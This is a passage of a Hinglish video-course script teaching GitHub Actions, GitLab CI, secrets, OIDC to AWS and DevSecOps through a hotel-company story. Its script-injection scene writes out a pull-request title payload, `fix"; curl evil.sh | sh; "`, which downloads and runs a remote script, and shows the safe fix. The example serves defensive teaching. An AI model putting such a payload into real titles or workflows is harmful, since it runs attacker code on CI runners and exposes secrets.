# ✍️ 02: SCRIPT — SESSION-20: GitHub Actions and DevSecOps
### *DevOps with AI: Build, Ship, Fix — Original Hinglish Script (Faceless Production Edition)*
*Rules: 3s visual hook + promise + course story (Atithi Hotels) + hands-on lab in every episode + binge bridge. Topic map: `SYLLABUS_BLUEPRINT.md` (original wording). Story words: `ANALOGY_STORY.md` (version 2). Story scenes use story words only; real names come in a separate "Ab asli naam" scene; teaching and lab scenes use real names only.*

## 🎯 Production Metadata
- **Script ID:** `DEVOPS-S20`
- **Story version:** v2 (2026-12-03). Git and Jenkins module roll-out.
- **Focus:** GitHub Actions (workflow, events, jobs, steps, hosted and self-hosted runners, a GitLab CI comparison), matrix, cache, concurrency, artifacts, `needs` and `if`, secrets, token permissions, environments with approval, script injection, OIDC to AWS, a leaked-secret response, DevSecOps layers (secrets scan, SAST, dependency scan, image scan, IaC scan), pre-commit as the first gate, gates and triage
- **Builds on:** Session 07 (pytest), Session 09 (roles, trust policy, STS, leak response), Session 16 and 16B (hooks, branch protection, pull requests), Session 17 to 19 (Jenkins: pipeline, credentials, agents)
- **Story position:** Zoom level 3, head office. Conveyor ab vault ke andar hi bani hai, bina alag foreman ke. Aur inspection conveyor ka hissa ban jaati hai: ek blueprint inspector aur finished stall designs ke liye ek X-ray, taaki kharab design catalogue tak pahunche hi nahi.
- **Story words introduced:** vault ke andar ki conveyor (GitHub Actions), conveyor sheet (workflow file), conveyor ko jagane wali ghatna (event), vault ki di hui taazi workbench (GitHub-hosted runner), apni workbench (self-hosted runner), doosra vault (GitLab), bahar se udhaar aujaar aur uska serial number (action, pinned SHA), kal ke saamaan ki shelf (cache), har combination par wahi jaanch (matrix), vault ki key cabinet (GitHub secrets), "haan" wala darwaza (environment with required reviewers), review request ka title jo hukm ban gaya (script injection), vault ki likhi taazi chitthi (OIDC token), blueprint inspector (SAST: CodeQL, SonarQube), supplier parts ki recall list (dependency scan), stall design ka X-ray (Trivy image scan), master plan ki jaanch (IaC scan). Duty badge aur badge desk (IAM role, STS), timetable (cron), standard manual (shared library) pichhle sessions se.
- **Lab project:** Atithi's `rooms-service`, a small Python (Flask) service: tests on every push, a matrix, a cache, an approval for production, and a security job that fails on a known-vulnerable package.
- **Cost rule:** GitHub-hosted runner minutes and Actions storage have plan limits that change. Check the live billing page. A self-hosted runner on an EC2 instance is billed while it runs. Delete test secrets and roles at the end of the lab.
- **Episodes:**
  - Episode 1: GitHub Actions: Workflow, Event, Job
  - Episode 2: Tez aur Samajhdar: Matrix, Cache, Artifact
  - Episode 3: Secrets aur Bina Key ka Deploy: OIDC
  - Episode 4: Pipeline mein Security: DevSecOps

---

# 📺 EPISODE 1: GitHub Actions

### [00:00 – 01:55] Scene 1: Foreman ke Bina Conveyor (sirf kahaani)
**[VISUAL: The vault, now with a conveyor built into it. A conveyor sheet sits in a special folder beside the blueprints. A new revision, a review request, a button, or a timetable wakes the conveyor. Stations stand side by side; inside a station the steps go in order. For each station the vault hands over a fresh, empty workbench and clears it away after. A second picture: a team's own workbench in a back hall, phoning out to the vault; a warning: "khule vault par kabhi nahi". A second vault next door, from another company, with its own conveyor sheet. Last, a station borrows a tool from outside; three tags on it: "jo kal tak mila" (red), "version v7" (amber), "serial number 3f2a..." (green).]**

**(Voiceover):**
Jenkins mein humne ek foreman hire kiya, uska daftar chalaya, uske attachments, backup aur workbenches sambhaale. Ab ek doosra tareeka: conveyor seedha vault ke andar hi bani hai. Conveyor ki sheet ek khaas folder mein, blueprint ke bagal mein. Kuch ghatnaayein conveyor ko jagaati hain: naya revision, review request, ek button, ya timetable. Stations saath saath chalte hain, aur har station ke andar kadam ek ke baad ek. Har station ke liye vault ek taazi, khaali workbench deta hai, aur kaam ke baad use hata deta hai; foreman ka daftar sambhalne ki zaroorat nahi. Chahein to team apni workbench bhi laga sakti hai, back hall mein, jo khud vault ko phone karke kaam leti hai. Par khule vault par aisi workbench kabhi nahi, kyunki koi bhi baahar wala apna kaam us par chala sakta hai. Bagal mein ek doosri company ka vault bhi hai, jisme apni conveyor hai, bas sheet ka naam aur shabd alag. Aur kabhi kabhi station bahar se ek aujaar udhaar leta hai. Us aujaar ko "jo kal tak mila" kehkar mat bulao; version se bulana theek hai, serial number se sabse surakshit. Ab asli naam.

### [01:55 – 02:35] Scene 2: Ab Asli Naam: Workflow, Event, Job, Step, Runner
**[VISUAL: A decoder card: the conveyor inside the vault → GitHub Actions; the sheet in a special folder → a workflow file in `.github/workflows/`; what wakes it → an event under `on:` (`push`, `pull_request`, `workflow_dispatch`, `schedule`); stations side by side → `jobs` (parallel by default); steps in order → `steps`; a fresh workbench from the vault → a GitHub-hosted runner; the team's own workbench → a self-hosted runner; the other vault → GitLab and `.gitlab-ci.yml`; a borrowed tool → an action under `uses:`; "jo kal tak mila", version, serial number → `@main`, `@v7`, a full commit SHA.]**

**(Voiceover):**
Vault ke andar ki conveyor hai GitHub Actions, aur sheet hai `.github/workflows/` mein ek workflow file. Jagaane wali ghatna hai event, jo `on:` mein likhte hain. Saath saath stations hain `jobs`, aur kadam hain `steps`. Vault ki taazi workbench hai GitHub-hosted runner, aur apni workbench self-hosted runner. Doosra vault hai GitLab. Udhaar aujaar hai `uses:` wala action, aur serial number hai poora commit SHA.

### [02:35 – 03:55] Scene 3: Workflow ke Hisse
**[VISUAL: A YAML file with colour-coded sections: `name`, `on` (events), `jobs` → `test` → `runs-on`, `steps`. A diagram: event → workflow → jobs (side by side) → steps (in order). A table comparing Jenkins words to Actions words: Jenkinsfile → workflow, stage → job, step → step, agent → runner.]**

**(Voiceover):**
GitHub Actions mein CI repo ke andar hi hai. Workflow ek YAML file hai. `on` batata hai kaun sa event workflow chalayega: `push`, `pull_request`, `workflow_dispatch` jo button se chalta hai, ya `schedule` jo cron ki tarah chalta hai, aur UTC mein. `jobs` mein kaam hote hain, aur ye default mein ek saath chalte hain. Har job ke paas `runs-on` hota hai, yaani kaun sa runner, jaise `ubuntu-latest`, ek bilkul saaf VM jo job ke baad hata di jaati hai. Job ke andar `steps` ek ke baad ek: ya `run` se shell command, ya `uses` se koi taiyaar action, jaise `actions/checkout`. Jenkins se tulna: Jenkinsfile ki jagah workflow, stage ki jagah job, aur agent ki jagah runner. Chhote aur medium projects ke liye ye bahut sahulat wala hai, kyunki Jenkins server sambhalna nahi padta.

### [03:55 – 04:55] Scene 4: Pehla Workflow
**[VISUAL: A `ci.yml` for the Flask service: checkout, setup-python, install, pytest. The Actions tab shows a green run with per-step logs and timings.]**

**(Voiceover):**
Ek chhoti Python service ki CI:
```yaml
name: ci
on: [push, pull_request]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-python@v7
        with: { python-version: '3.12' }
      - run: pip install -r requirements.txt
      - run: pytest -q
```
Push karte hi Actions tab mein run dikhta hai, har step ke log ke saath. Test fail ho to pull request par laal cross aata hai, aur wahi Session 19 jaisa required check ban sakta hai. Ek aur cheez: step ka exit code non-zero ho to job fail. Ye wahi Session 6 ka sabak hai, jo har CI tool ke neeche chalta hai.

### [04:55 – 05:55] Scene 5: Runner: Hosted aur Self-hosted
**[VISUAL: Two runner types. Left: GitHub-hosted, a fresh virtual machine per job with a small meter of minutes. Right: self-hosted, your own EC2 instance in a private subnet, with a connection arrow going out to GitHub. A warning on the right: "never on a public repo".]**

**(Voiceover):**
Runner do tarah ke hote hain. GitHub-hosted: har job ke liye ek naya saaf VM, jise GitHub chalata hai, aur uske minutes ka hisaab plan ke saath badalta hai, isliye live billing page dekho. Self-hosted: aapki apni machine, jaise Session 19 ka private subnet wala agent, jo bahar ki taraf GitHub se judti hai. Ye tab kaam aata hai jab job ko aapke private network tak pahunchna ho, ya khaas hardware chahiye. Par ek chetavni: self-hosted runner ko public repo par kabhi mat chalao. Koi bhi pull request ka code us runner par chal sakta hai, aur wahan se aapke network tak raasta hai.

### [05:55 – 09:50] Scene 6: GitLab CI
**[VISUAL: Two platforms side by side. Left: GitHub with `.github/workflows/ci.yml`. Right: GitLab with `.gitlab-ci.yml` in the repo root. A translation table: workflow → pipeline, job → job, steps → `script`, `on:` → `rules:`, `runs-on` → runner and `tags`, artifacts and cache, Pages → a job named `pages` with a `public` folder. A short `.gitlab-ci.yml` with `stages`, `image`, `script`.]**

**(Voiceover):**
Har team GitHub par nahi hoti. GitLab ek aur Git platform hai jisme CI pehle se andar hai, aur uski file ka naam `.gitlab-ci.yml` hai, repo ki jad mein. Vichar wahi, alfaaz alag. Pehle `stages` ki list: `build`, `test`, `deploy`. Ek stage ke jobs saath chalte hain, aur stages ek ke baad ek. Har job mein `image`, yaani kis container image ke andar chalega, aur `script`, yaani commands ki list. GitHub ke `on:` ki jagah `rules:` tay karta hai ki job kab banega, jaise sirf default branch par. `needs` se job stage ka intezaar kiye bina shuru ho sakta hai. Artifacts aur cache ke wahi do idea. GitLab mein bhi use runner kehte hain, aur `tags` se tay hota hai ki kaunsa runner kaam uthaye. Wahi dhyaan: apna runner public repo par mat lagao. Ek bonus: `pages` naam ki job `public` folder ko GitLab Pages par website bana deti hai. Aap kisi bhi platform par ho, pin karna, secrets ko masked variables mein rakhna, aur chhoti pipeline, ye sab sikha hua kaam aata hai. Lab: apni `ci.yml` ko kaagaz par `.gitlab-ci.yml` mein likho, aur dekho kaunsa hissa seedha mil jaata hai.

### [09:50 – 11:05] Scene 7: Action ko Pin Karo
**[VISUAL: Three ways to reference an action. `actions/checkout@v7` (a moving tag), `some-org/tool@main` (a branch, red), `some-org/tool@3f2a...` (a full commit SHA, green). A Dependabot pull request that updates the SHA with a comment of the version.]**

**(Voiceover):**
`uses:` mein aap kisi aur ka code apne workflow mein bula rahe ho. Isliye usse bharose se bulao. Branch ka naam, jaise `@main`, kabhi nahi: wo kal kuch bhi ho sakta hai. Tag, jaise `@v7`, theek hai bharose ke publishers ke liye. Version number badalte rehte hain: jo hum likhte hain wo November 2026 ke hain, aur actions ka releases page dekh kar apna version chuno. Sabse surakshit: poora commit SHA, jaise `@3f2a...`, jo badal nahi sakta. Tab updates ko haath se mat dhoondho: Dependabot actions ke updates ke pull request khud bana deta hai, jisme SHA aur version dono likhe hote hain. Reviewer un pull requests ko review karke merge karta hai. Aur ek aur niyam: third-party action jo aapke secrets dekhti ho, use pehle padh lo.

### [11:05 – 14:55] Scene 8: Lab: Apna Workflow Banao
**[VISUAL: A small Flask repo with `app.py`, `test_app.py` and `requirements.txt`. Add the workflow file, push, green check. Break a test, push, red check on the pull request. Branch protection requires the check.]**

**(Voiceover):**
Lab. Ek chhota repo banao jisme `app.py` mein ek function ho, jaise `nights(check_in, check_out)`, aur `test_app.py` mein `pytest` ke do tests. `.github/workflows/ci.yml` mein upar wala workflow rakho, aur push karo. Actions tab mein run kholo aur har step ka log dekho. Ab ek test jaan boojh kar tod do, ek branch par, aur pull request kholo. Check laal hoga. Phir branch protection mein ye check required karo, jaise Session 19 mein Jenkins ka check tha, aur dekho ki merge ka button grey ho jaata hai. Test theek karo aur check hara. Ab aapka CI repo ke andar hi rehta hai, aur uske badlaav bhi pull request se hote hain.

Is session ka ticket, ATITHI-020. Mrs. Mehta kehti hain: "Koi bhi badlaav bina jaanch ke andar na jaye, aur koi galti se password code mein na daal de." Done when: har push par test aur security check chale, fail hone par merge ruk jaye, production deploy ek insaan ke approve karne tak rukkar rahe, aur secret wala commit hook mana kare. Ant mein handover note likhna aur saaf likhna ki self-hosted runner abhi test nahi hue.

### [14:55 – 15:15] Scene 9: Recap aur Bridge
**[VISUAL: A card: "workflow = Jenkinsfile · on = event · jobs side by side · steps in order · hosted runner vs self-hosted · pin actions · required check".]**

**(Voiceover):**
Recap: workflow, job aur step, runner ke do tareeke, aur action ko pin karna. Ab workflow ko tez aur samajhdar banate hain. Kahaani mein agla kadam: kal ke saamaan ki shelf, aur har combination par wahi jaanch.

---

# 📺 EPISODE 2: Tez aur Samajhdar

### [00:00 – 01:40] Scene 1: Barah Minute ki Conveyor, Roz Chaalis Baar (sirf kahaani)
**[VISUAL: A run bar: "12 min", with a repeating "saamaan laao" segment of 4 minutes. A shelf keeps yesterday's materials, labelled with a fingerprint of the materials list; if the list has not changed, the materials come off the shelf and the run takes 8 minutes. The same check stamped out over every combination: two kinds of halls, three versions of the tools, six small checks side by side. Two revisions pushed a minute apart: the older run is called off. One station packs its result in a tray and hands it to the next station, which runs only for the master. The standard manual from Session 18 appears again, now as a shared conveyor sheet that other sheets call by edition. A timetable wakes a night check; a button on the wall starts a run with a choice.]**

**(Voiceover):**
Atithi ki conveyor barah minute leti hai, aur din mein chaalis baar chalti hai. Team ka bahut samay intezaar mein jaata hai, aur designer us beech doosra kaam shuru kar deta hai. Har run mein chaar minute sirf saamaan laane mein. Isliye kal ka saamaan ek shelf par rakha jaata hai, aur shelf par saamaan ki soochi ki ungli ki chhaap. Soochi nahi badli, to saamaan shelf se. Phir, Atithi ki service alag alag halls mein alag tool versions par chalti hai, to wahi jaanch har combination par, saath saath. Do revisions ek minute ke andar aaye, to purani run band. Ek station apna natija ek tray mein rakh kar agle station ko deta hai, aur wo agla station sirf master par chalta hai. Session 18 ka standard manual yahan bhi hai: ek saanjhi conveyor sheet, jise baaki sheets edition ke naam se bulati hain. Aur conveyor sirf naye revision par nahi jaagti: timetable raat ko ek jaanch chalata hai, aur deewar par ek button bhi hai. Ab asli naam.

### [01:40 – 02:10] Scene 2: Ab Asli Naam: Cache, Matrix, Concurrency, Artifacts
**[VISUAL: A decoder card: yesterday's materials on a shelf → a cache; the fingerprint of the materials list → a cache key such as `hashFiles('requirements.txt')`; the same check over every combination → `strategy.matrix`; calling off the older run → `concurrency` with `cancel-in-progress`; the tray handed to the next station → artifacts with `needs`; "only for the master" → `if: github.ref == 'refs/heads/main'`; the shared conveyor sheet → a reusable workflow (`workflow_call`); the timetable → `schedule` (cron, UTC); the button → `workflow_dispatch`.]**

**(Voiceover):**
Kal ke saamaan ki shelf hai cache, aur ungli ki chhaap hai cache key. Har combination par jaanch hai matrix. Purani run band karna hai `concurrency`. Tray hai artifact, aur agla station `needs` se intezaar karta hai. Saanjhi sheet hai reusable workflow. Timetable hai `schedule`, aur button hai `workflow_dispatch`.

### [02:10 – 03:15] Scene 3: Cache: Kal ki Mehnat Aaj Kaam Aaye
**[VISUAL: A cache step keyed by the hash of `requirements.txt`. First run: "cache miss", save. Second run: "cache restored". A caution tag: "key changes when the file changes".]**

**(Voiceover):**
Agar workflow barah minute leta hai aur din mein chaalis baar chalta hai, to cache, matrix aur concurrency bahut farq daalte hain. Cache mein dependencies ko ek baar download karke save kar lete hain, aur agli run mein wahi se utha lete hain. Key ek hash hoti hai, jaise `requirements.txt` ki, `hashFiles('requirements.txt')`. Jab tak file nahi badli, key wahi, aur cache wapas mil jaata hai. File badli to nayi key aur naya download. Aasaan tareeka: `actions/setup-python` mein `cache: pip` likh do, to ye sab apne aap hota hai. Ek chetavni: cache sirf speed ke liye hai, sahi result ke liye nahi. Workflow cache ke bina bhi chalna chahiye, bas dheema.

### [03:15 – 04:15] Scene 4: Matrix: Ek Job, Kai Combination
**[VISUAL: `strategy.matrix` with `python: ['3.11','3.12','3.13']` and `os: [ubuntu-latest, windows-latest]` expanding into six small job boxes. A `fail-fast` switch, and `include` and `exclude` examples.]**

**(Voiceover):**
Matrix ek job ko kai combinations par chalata hai. Do operating systems aur teen Python versions, to chhe jobs ek saath. Isse compatibility ek saath pakdi jaati hai: Atithi ki service server par 3.12 par chalegi, par developer ke laptop par 3.11 ho sakta hai. `fail-fast` ka matlab ek job fail hone par baaki rok do. `include` aur `exclude` se kuch combination jodna ya hatana hota hai. Ek ghar ki baat: chhe jobs ka matlab chhe guna minutes ka hisaab, isliye matrix wahi rakho jo sach mein chahiye. Session 18 ke parallel stages ka yahi bada roop hai.

### [04:15 – 05:15] Scene 5: Concurrency aur Artifacts
**[VISUAL: Two quick pushes to the same branch; the first run is cancelled by `concurrency: { group: ci-${{ github.ref }}, cancel-in-progress: true }`. Then a `build` job uploading `dist/` and a `deploy` job with `needs: build` downloading it, and `if: github.ref == 'refs/heads/main'`.]**

**(Voiceover):**
Do baar jaldi jaldi push karne par pehli run bekaar hai. `concurrency` ke group aur `cancel-in-progress: true` se purani run apne aap cancel ho jaati hai. Ye Jenkins ke `disableConcurrentBuilds` ka dusra roop hai. Ek job ka natija doosre job ko dena ho, to artifacts: `upload-artifact` se `build` job ka output save karo, aur `needs: build` ke saath `deploy` job mein `download-artifact`. `if: github.ref == 'refs/heads/main'` se deploy sirf `main` par. Version 4 ke artifacts ke naam har run mein alag hone chahiye, isliye matrix mein naam mein combination jodo. Aur artifacts ki ek retention period hoti hai, jisse storage ka kharcha bachta hai.

### [05:15 – 06:10] Scene 6: Reusable Workflow
**[VISUAL: A shared repo `atithi-workflows` with `.github/workflows/python-ci.yml` declared `on: workflow_call` with inputs. Ten services each calling it in four lines: `uses: atithi/atithi-workflows/.github/workflows/python-ci.yml@v1`.]**

**(Voiceover):**
Session 18 mein humne dus services ke liye Jenkins shared library dekhi thi. Actions mein iska roop reusable workflow hai. Ek shared repo mein ek workflow `on: workflow_call` ke saath likhte ho, jo inputs leta hai, jaise Python version. Aur har service ka workflow sirf chaar line mein use bulata hai: `uses: atithi/atithi-workflows/.github/workflows/python-ci.yml@v1`. Wahi niyam: version tag lagao, `@v1`, taaki ek badlaav sab ko ek saath na tode, aur use bhi pull request se review karo. Is tarah nayi service ka workflow chhota rehta hai aur standard sab jagah ek jaisa.

### [06:10 – 07:05] Scene 7: Schedule aur Manual Run
**[VISUAL: A workflow with `on: schedule: - cron: '30 20 * * *'` and `workflow_dispatch` with an input `environment`. A calendar showing the run at 02:00 India time. A "Run workflow" button in the Actions tab with a dropdown.]**

**(Voiceover):**
Workflow sirf push par nahi chalta. `schedule` ke saath `cron: '30 20 * * *'` roz ek tay samay par chalta hai, jaise raat ka dependency scan, kyunki kal tak jo package theek tha, aaj uski nayi kamzori mil sakti hai. Dhyaan: ye cron UTC mein hai, to `20:30` UTC Bharat mein raat ke do bajte hain. Aur `workflow_dispatch` ek button hai: Actions tab mein "Run workflow" dabao, aur inputs chuno, jaise `environment`. Isse haath se deploy ya re-run bina nayi commit ke. Ek niyam: schedule sirf default branch ke workflow se chalta hai.

### [07:05 – 09:50] Scene 8: Lab: Matrix, Cache aur Artifact
**[VISUAL: The previous workflow upgraded: matrix Python 3.11 and 3.12, `cache: pip`, a step `pytest --junitxml=report.xml`, and `upload-artifact` with `name: report-${{ matrix.python }}`. The run page shows two parallel jobs and "Cache restored" on the second run.]**

**(Voiceover):**
Lab. Pichhle workflow mein `strategy: matrix: python: ['3.11','3.12']` jodo, aur `python-version: ${{ matrix.python }}`. `setup-python` mein `cache: pip` likho. Ek step mein `pytest --junitxml=report.xml`, aur `upload-artifact` mein `name: report-${{ matrix.python }}`. Ab `concurrency` ka block bhi jodo. Do baar push karo. Doosri baar log mein "Cache restored" dikhega aur run tez hogi. Ek aur test: jaldi jaldi do push karo aur dekho ki pehli run cancel ho gayi. Aakhir mein run page se artifacts download karke dekho.

### [09:50 – 10:15] Scene 9: Recap aur Bridge
**[VISUAL: A card: "cache keyed by lockfile · matrix = many combos · concurrency cancels old runs · artifacts + needs + if · reusable workflow · schedule in UTC".]**

**(Voiceover):**
Recap: cache, matrix, concurrency, artifacts aur reusable workflow. Ab deploy ke liye secrets, aur bina stored key ke AWS tak pahunchne ka tareeka. Kahaani mein agla kadam: vault ki key cabinet, "haan" wala darwaza, aur badge desk ke liye taazi chitthi.

---

# 📺 EPISODE 3: Secrets aur OIDC

### [00:00 – 02:10] Scene 1: Lambi Chaabi ka Bojh (sirf kahaani)
**[VISUAL: The landlord's office key kept in the vault's key cabinet, with a tag "jab tak koi badle nahi, chalti rahegi". An outside contractor's review request tries to read it; the vault refuses, because requests from outside copies never get the cabinet. A door marked "production" with a named person who must say "haan" before the station goes through, and its own drawer of keys that only that station sees. A review request whose title is a sly instruction; the station reads the title straight into its orders and obeys it. The safe way: the title is first put into a labelled envelope and only read as text. Then the key-free way: the workbench asks the vault for a fresh signed note ("main Atithi ke rooms project ki master conveyor hoon"), shows it at the landlord's badge desk, the desk checks its rule for which project and which draft, and hands back a duty badge that works for a few minutes. Last: a key was written into the blueprint by mistake. Order on the wall: 1 band karo, 2 logbook dekho, 3 book se hatao, 4 pehra lagao.]**

**(Voiceover):**
Conveyor ko landlord ke office mein kaam karna hai. Ek tareeka: office ki chaabi vault ki key cabinet mein rakho. Par wo lambi chaabi hai: jab tak koi badle nahi, chalti rehti hai, aur leak ho sakti hai. Vault ek suraksha deta hai: baahar ki copy se aayi review request ko cabinet milti hi nahi. Production ka ek alag darwaza hai: ek tay insaan ki "haan" ke bina station aage nahi jaata, aur us darwaze ki apni drawer hai, jo sirf usi station ko milti hai. Ek chaalaak khatra bhi hai. Kisi ne review request ke title mein hi ek hukm likh diya, aur station ne title ko seedha apne nirdesh mein padh kar wo hukm maan liya. Surakshit tareeka: title pehle ek label wale lifafe mein, aur phir sirf text ki tarah padho. Aur sabse achha: chaabi ho hi nahi. Workbench vault se ek taazi, signed chitthi maangti hai: "main rooms project ki master conveyor hoon". Wo chitthi landlord ki badge desk par dikhati hai. Desk apna niyam dekhti hai, kaun sa project aur kaun sa draft allowed hai, aur kuch minute ke liye ek duty badge de deti hai. Aur agar kabhi chaabi galti se blueprint mein likh di gayi, to pehle chaabi band, phir logbook, phir book se hatana, aur phir pehra. Ab asli naam.

### [02:10 – 02:50] Scene 2: Ab Asli Naam: Secrets, Environments, Script Injection, OIDC
**[VISUAL: A decoder card: the vault's key cabinet → GitHub Actions secrets (`${{ secrets.NAME }}`); outside copies get no cabinet → pull requests from forks get no secrets; the production door → an environment with required reviewers and environment secrets; the title read as an order → script injection through `${{ github.event... }}` in `run:`; the labelled envelope → passing it through `env:`; the fresh signed note → an OIDC token from GitHub; the badge desk → AWS STS; its rule → the role's trust policy with the `sub` condition; the few-minute badge → temporary credentials; the order on the wall → revoke, check logs, clean history, add push protection and a pre-commit hook.]**

**(Voiceover):**
Vault ki key cabinet hai GitHub Actions secrets, aur fork se aaye pull requests ko secrets nahi milte. Production ka darwaza hai environment, required reviewers ke saath. Title ka hukm ban jaana hai script injection, aur lifafa hai `env:`. Taazi chitthi hai OIDC token, badge desk hai AWS STS, uska niyam hai role ki trust policy, aur kuch minute ka badge hai temporary credentials.

### [02:50 – 04:15] Scene 3: Secrets, Environments aur Token ki Ijaazat
**[VISUAL: Settings → Secrets and variables → Actions: repository secrets, environment secrets, variables. Usage `${{ secrets.NAME }}`. An environment `production` with required reviewers. A workflow header `permissions: { contents: read }`.]**

**(Voiceover):**
AWS ki access key ko GitHub secrets mein rakhna sahi shuruaat hai, par wo long-lived key hai, Session 9 ka wahi sabak. Pehle secrets ka sahi tareeka, phir OIDC. Secrets repository ya environment level par rakhte hain, aur workflow mein `${{ secrets.NAME }}` se use karte hain. Log mein GitHub unhe mask karta hai, par Session 19 ki baat yaad rakho: masking ek parda hai, taala nahi. Fork se aane wale pull requests ko secrets nahi milte, jo achha safety feature hai. `production` jaise environment mein required reviewers lag sakte hain, jisse deploy tabhi chalta hai jab koi insaan haan kahe, aur environment ke secrets sirf us job ko milte hain. Ye suvidha plan par nirbhar hai, isliye dekh lo. Aur workflow ke `GITHUB_TOKEN` ki ijaazat `permissions:` block se kam rakho, jaise `contents: read`, taaki bhool se bhi wo zyada na kar sake.

### [04:15 – 05:25] Scene 4: Script Injection: Title Mein Command
**[VISUAL: A pull request title: `fix"; curl evil.sh | sh; "`. A workflow step `run: echo "${{ github.event.pull_request.title }}"`, with the title expanded into the shell and executed. The safe version: `env: TITLE: ${{ github.event.pull_request.title }}` and `run: echo "$TITLE"`.]**

**(Voiceover):**
Ek bahut aam galti. Workflow mein `run: echo "${{ github.event.pull_request.title }}"` likha hai. `${{ }}` ke andar ki cheez shell chalne se pehle text mein bhar di jaati hai. Agar koi pull request ka title likhe `fix"; curl evil.sh | sh; "`, to wo title command ban jaata hai aur aapke runner par chal jaata hai. Ye script injection hai, aur Session 17 ke double quotes ke jaal ka bada bhai. Hal: bahar ke text ko pehle `env:` mein daalo, aur shell mein `"$TITLE"` ki tarah use karo, jahan shell use sirf data maanta hai. Aur `pull_request_target` jaise events se bacho, kyunki wo base repo ke secrets ke saath bahar ka code chala sakte hain.

### [05:25 – 06:55] Scene 5: OIDC: IAM Role Bina Stored Key ke
**[VISUAL: A sequence. 1: the workflow asks GitHub for an identity token. 2: it presents the token to AWS STS. 3: STS checks the role's trust policy (repo and branch or environment). 4: STS returns short-lived credentials. A YAML snippet: `permissions: { id-token: write, contents: read }` and `aws-actions/configure-aws-credentials@v6` with `role-to-assume` and `aws-region`.]**

**(Voiceover):**
OIDC mein runner GitHub se ek chhota identity token maangta hai, use AWS STS ke saamne rakhta hai, aur STS dekhta hai ki role ki trust policy ke hisaab se ye repo aur branch ya environment allowed hai ya nahi. Allowed ho to chhota, kuch minute ka credential milta hai, jaise Session 9 ke assume-role mein tha. Koi key GitHub mein hai hi nahi. Workflow mein `permissions: id-token: write` aur `aws-actions/configure-aws-credentials` ke saath `role-to-assume`. AWS mein ek identity provider `token.actions.githubusercontent.com` banta hai, aur role ki trust policy mein `sub` ki shart likhte hain, jaise `repo:atithi/rooms-service:ref:refs/heads/main`. Dhyaan: GitHub ke naye repos mein `sub` ke andar owner aur repo ke ID bhi jude hote hain, jaise `repo:atithi@123/rooms-service@456:ref:refs/heads/main`. Isliye pehle ek chhote debug step se apne run ka asli `sub` dekho, aur wahi trust policy mein likho, warna AWS `Not authorized` kahega. Ye shart zaroori hai: bina iske koi bhi repo wo role le sakta hai.

### [06:55 – 08:10] Scene 6: Secret Leak Ho Gaya: Pehle Kya
**[VISUAL: A commit with a real key. A timeline: 1 Revoke the key right now. 2 Check the logs for use. 3 Remove it from history. 4 Add a guard so it cannot repeat. A line: "History cleaning comes last, not first".]**

**(Voiceover):**
Kisi ne galti se key commit kar di. Session 9 ka kram yahan bhi wahi: pehle key band karo, history baad mein. Ek, us key ko turant revoke ya deactivate karo, kyunki jab tak wo push hui, usse ek bot padh chuka ho sakta hai. Do, CloudTrail jaise logs se dekho ki us key se kuch hua ya nahi. Teen, tab history se hatao, `git filter-repo` ya BFG jaise tool se, aur team ko bolo ki sab dobara clone karein. Chaar, aage ke liye pehra: GitHub ka secret scanning aur push protection, aur ek pre-commit hook jo commit se pehle hi key pakad le. Seedha sabak: history saaf karne se key wapas safe nahi hoti. Safe tab hoti hai jab wo band ho.

### [08:10 – 11:25] Scene 7: Lab: Secret, Environment aur Approval
**[VISUAL: A secret `DEMO_TOKEN`. A workflow step with `env: DEMO_TOKEN: ${{ secrets.DEMO_TOKEN }}` and `run: echo "length=${#DEMO_TOKEN}"`. An environment `production` with a required reviewer; the `deploy` job waits for a button. A second job showing the injection-safe pattern.]**

**(Voiceover):**
Lab. Repo mein ek secret `DEMO_TOKEN` banao. Workflow mein `env: DEMO_TOKEN: ${{ secrets.DEMO_TOKEN }}` aur `run: echo "length=${#DEMO_TOKEN}"`. Phir ek environment `production` banao aur khud ko required reviewer rakho. `deploy` job mein `environment: production` likho. Run karo: job approval par rukega, aur haan dene ke baad hi chalega. Ek aur step jodo jo pull request ka title `env:` ke raaste padhe, aur `"$TITLE"` ki tarah echo kare. Agar aapke paas AWS account hai, to ek OIDC provider aur ek role banao jiski trust policy mein sirf aapka repo ho, aur `aws sts get-caller-identity --query UserId --output text` chala kar dekho (poora output mat chhapo: usme account number aata hai, aur public repo ke logs sabko dikhte hain). Lab ke baad role aur provider hata do.

### [11:25 – 11:45] Scene 8: Recap aur Bridge
**[VISUAL: A card: "secrets scoped · permissions least · environment approval · never put ${{ }} text into run · OIDC > static keys with a trust policy · leak: revoke first".]**

**(Voiceover):**
Recap: secrets, token ki ijaazat, script injection aur OIDC. Ab pipeline mein security checks: DevSecOps. Kahaani mein agla kadam: conveyor ke har station par inspection, blueprint inspector se stall design ke X-ray tak.

---

# 📺 EPISODE 4: Pipeline mein Security

### [00:00 – 01:40] Scene 1: Inspection Aakhir mein Kyun? (sirf kahaani)
**[VISUAL: A line: blueprint → fabricate → inspect → deliver → open to guests. At the far end a single safety officer holds a "stop" sign and the opening is delayed by weeks. The next frame: five small inspection points along the conveyor. 1 A check for keys written into the blueprint. 2 The blueprint inspector reading our own drawings for known bad patterns. 3 A recall list for parts bought from suppliers. 4 An X-ray of the finished stall design. 5 A check of the master plan that books halls. Before all of them, the designer's own check at the desk before writing into the revision book; the designer can skip it, the conveyor's checks cannot be skipped. A triage board: "abhi theek karo", "risk maana (kaaran aur aakhri tareekh ke saath)", "galat alarm".]**

**(Voiceover):**
Pehle Atithi mein suraksha ka ek hi afsar tha, jo opening se bilkul pehle aata tha. Ek badi kami mili, to hafton ki deri, aur sab ek doosre se naraaz. Ab inspection conveyor ke har padaav par hai, chhoti chhoti, shuru se. Paanch jaanch. Ek: kahin blueprint mein koi chaabi to nahi likh di. Do: blueprint inspector, jo hamari apni drawings mein jaane maane galat pattern dhoondhta hai. Teen: suppliers se aaye parts ki recall list. Chaar: finished stall design ka X-ray. Paanch: halls book karne wale master plan ki jaanch. Aur sabse pehle, designer ki apni desk par ek jaanch, book mein likhne se pehle. Wo jaanch designer chhod sakta hai, conveyor ki jaanch koi nahi chhod sakta. Aur har cheez par conveyor rokoge, to log alarm sunna band kar denge. Isliye sirf gambhir aur theek ho sakne wali kami par rokna, baaki ko board par: abhi theek karo, risk maana kaaran aur aakhri tareekh ke saath, ya galat alarm. Ab asli naam.

### [01:40 – 02:15] Scene 2: Ab Asli Naam: DevSecOps, SAST, SCA, Image Scan
